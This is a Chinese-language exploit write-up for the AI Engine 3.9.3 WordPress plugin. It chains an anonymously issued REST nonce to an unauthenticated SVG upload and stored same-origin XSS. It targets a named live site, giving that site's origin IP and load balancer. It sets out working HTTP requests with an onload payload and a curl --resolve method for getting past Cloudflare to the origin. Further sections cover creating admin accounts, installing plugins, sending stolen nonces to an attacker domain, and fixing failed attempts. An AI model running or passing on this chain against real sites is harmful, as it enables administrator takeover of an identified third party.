# WordPress AI Engine 3.9.3：匿名 restNonce → 无凭据文件上传 → 同源 SVG 存储型 XSS

## 一、结论
- 组件：AI Engine 3.9.3（WordPress 插件，REST 命名空间 `mwai/v1` 与 `mwai-ui/v1`）
- 入口：`/help/?rest_route=/mwai/v1/start_session`（取 nonce）+ `/help/?rest_route=/mwai-ui/v1/files/upload`（上传）
- 效果：无任何账号/Cookie，上传 `.svg` 至公开可读的 `/help/wp-content/uploads/YYYY/MM/<md5>.svg`，以 `image/svg+xml` 原样回吐且无 nosniff → 在站点源上执行攻击者内联脚本（同源存储型 XSS）。窗口 1 小时（文件过期）、限速 20 次/小时/IP。
- 边界：`.php/.phtml/.htm/.js` 被内容校验拒绝，**不是 RCE**。上传目录不做执行，只做托管。

## 二、前置条件
1. 目标为 WordPress 且装有 AI Engine 3.9.3（`/wp-content/plugins/ai-engine/readme.txt` 的 `Stable tag:` 可直接判版本）。
2. 无需任何账号、Cookie、Authorization。
3. Cloudflare 前置会拦截 multipart POST —— 需要直连源站 IP 并带正确的 Host 头。本例源站为 `63.176.89.47`，对应 ELB `bet-com-997695422.eu-central-1.elb.amazonaws.com`（该 ELB 公网可达）。
4. 受害者：在 1 小时内访问上传得到的 `.svg` URL 的 `/help/wp-admin` 管理员。

## 三、复现步骤（原文实测请求）

### 步骤 1：匿名取 restNonce
```
POST /help/?rest_route=/mwai/v1/start_session HTTP/1.1
Host: www.bangbet.com
Content-Type: application/json

{}
```
回显：
```
HTTP/1.1 200 OK
{"success":true,"sessionId":"<32hex sessionId>","restNonce":"<10hex restNonce>"}
```
证明：插件把可用于 wp_rest 校验的 nonce 匿名下发给任何访客（源码 `permission_callback=__return_true`，见 `classes/rest.php` / `classes/services/session.php`）。实测多次、不同来源 IP 均返回同一 nonce。

### 步骤 2：无凭据上传 SVG
```
POST /help/?rest_route=/mwai-ui/v1/files/upload HTTP/1.1
Host: www.bangbet.com
X-WP-Nonce: <步骤1的 restNonce>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="purpose"

chatbot
------X
Content-Disposition: form-data; name="file"; filename="s.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" onload="document.title='ARX_SVG'"><text>x</text></svg>
------X--
```
回显：
```
HTTP/1.1 200 OK
{"success":true,"data":{"id":"<32hex id>","url":"https://www.bangbet.com/help/wp-content/uploads/2026/11/<md5>.svg"}}
```
字段名固定：`purpose=chatbot`、`file`。URL 由服务端下发，不要自己拼日期目录。

### 步骤 3：回读，确认三个头部特征
```
GET /help/wp-content/uploads/2026/11/<md5>.svg HTTP/1.1
Host: www.bangbet.com
```
回显：
```
HTTP/2 200
content-type: image/svg+xml
content-security-policy: upgrade-insecure-requests
accept-ranges: bytes
server: nginx
(无 X-Content-Type-Options: nosniff，无 Content-Disposition)
<svg xmlns="http://www.w3.org/2000/svg" onload="document.title='ARX_SVG'"><text>x</text></svg>
```
判据：正文与上传内容逐字节一致 + 无 nosniff + 无 Content-Disposition + CSP 不阻内联脚本 → 浏览器直接打开该 URL 即在 bangbet.com 源执行 `onload` JS。

### 步骤 4：阴性对照（证明校验真实存在，排除"任意类型上传"）
```
POST /help/?rest_route=/mwai-ui/v1/files/upload
X-WP-Nonce: <有效 nonce>

(purpose=chatbot, file=p.php, 内容 <?php echo 'X';?>)
```
回显：`{"success":false,"message":"Invalid file type."}` —— `.php/.phtml/.htm/.js` 以及内容含 `<?php` 的 `.txt` 全部被拒。
另外：不带 `X-WP-Nonce` → `HTTP 401 {"code":"rest_forbidden"...}`（98B）；带伪造 nonce → `403 rest_cookie_invalid_nonce`。

### 步骤 5：（可选）匿名读上传元数据
```
POST /help/?rest_route=/mwai-ui/v1/files/list HTTP/1.1
Host: www.bangbet.com
X-WP-Nonce: <有效 nonce>
Content-Type: application/json

{"limit":50}
```
回显含 `path":"/var/www/html/wp-content/uploads/2026/11/<id>.pdf"`、`expires":"YYYY-MM-DD HH:MM:SS"`（约 1 小时后）——顺带泄露服务器绝对路径与过期策略。

## 四、同源 XSS 的利用形态
`<svg onload>` 在 `www.bangbet.com` 源执行，脚本可：
- 读 `document.cookie`（若 WP 会话 cookie 非 HttpOnly 部分）与页面内 `_wpnonce`；
- 以管理员身份 `fetch('/help/wp-admin/...')` 执行改密、建管理员、装插件等 CSRF 型操作；
- 用 `fetch` 把取到的 nonce 外带到攻击者域。
时间窗 = 文件 1 小时 TTL；诱导点可以是客服工单里的图片链接、社群发图、任何允许贴外链的入口。

## 五、其他文件面的实测结论（同 nonce 下全封闭）
- `/mwai/v1/settings/backups`、`/get_logs`、`/helpers/update_media_metadata`、`/helpers/create_image`、`/openai/files/upload`、`/mcp/*` → 全部 `401 rest_forbidden`。
- 跨会话删除文件 → `403 "No authorized files deleted"`（CVE-2026-16953 已修）。
- 结论：本版本剩下的就是"匿名上传 + 公开托管 + SVG 同源执行"这一条链。

## 六、常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + Cloudflare 拦截页（含 Ray ID） | 请求走了 CF | `curl --resolve <ELB域名>:443:<源站IP> -H 'Host: <域名>'` 直连源站 |
| 401 rest_forbidden | 没带/带错 X-WP-Nonce | 每个会话现取第 1 步 |
| 403 rest_cookie_invalid_nonce | nonce 过期（1h）或会话换了 | 重跑第 1 步 |
| `Invalid file type.` | 后缀被白名单挡 / svg 内含被过滤标签 | 先用最小合法 SVG 打通，再逐步加脚本 |
| 上传 200 但回读 404 | 手拼了错误的 YYYY/MM | 必须用响应里的 `data.url` |
| start_session 404/401 | 未装 AI Engine 或已是修复版 | 换路径，别再投时间 |

## 七、源码侧确认
AI Engine 3.9.3 官方包（`downloads.wordpress.org/plugin/ai-engine.3.9.3.zip`）：
- `classes/rest.php`：`start_session` 路由注册时 `permission_callback => '__return_true'`；上传路由只做 `check_rest_nonce`。
- `classes/modules/files.php`：扩展名/内容校验（`filter_authorized_files` 只校验跨会话归属，不做类型限制）。
- `classes/services/session.php`：session 与 nonce 的生成、1 小时 TTL。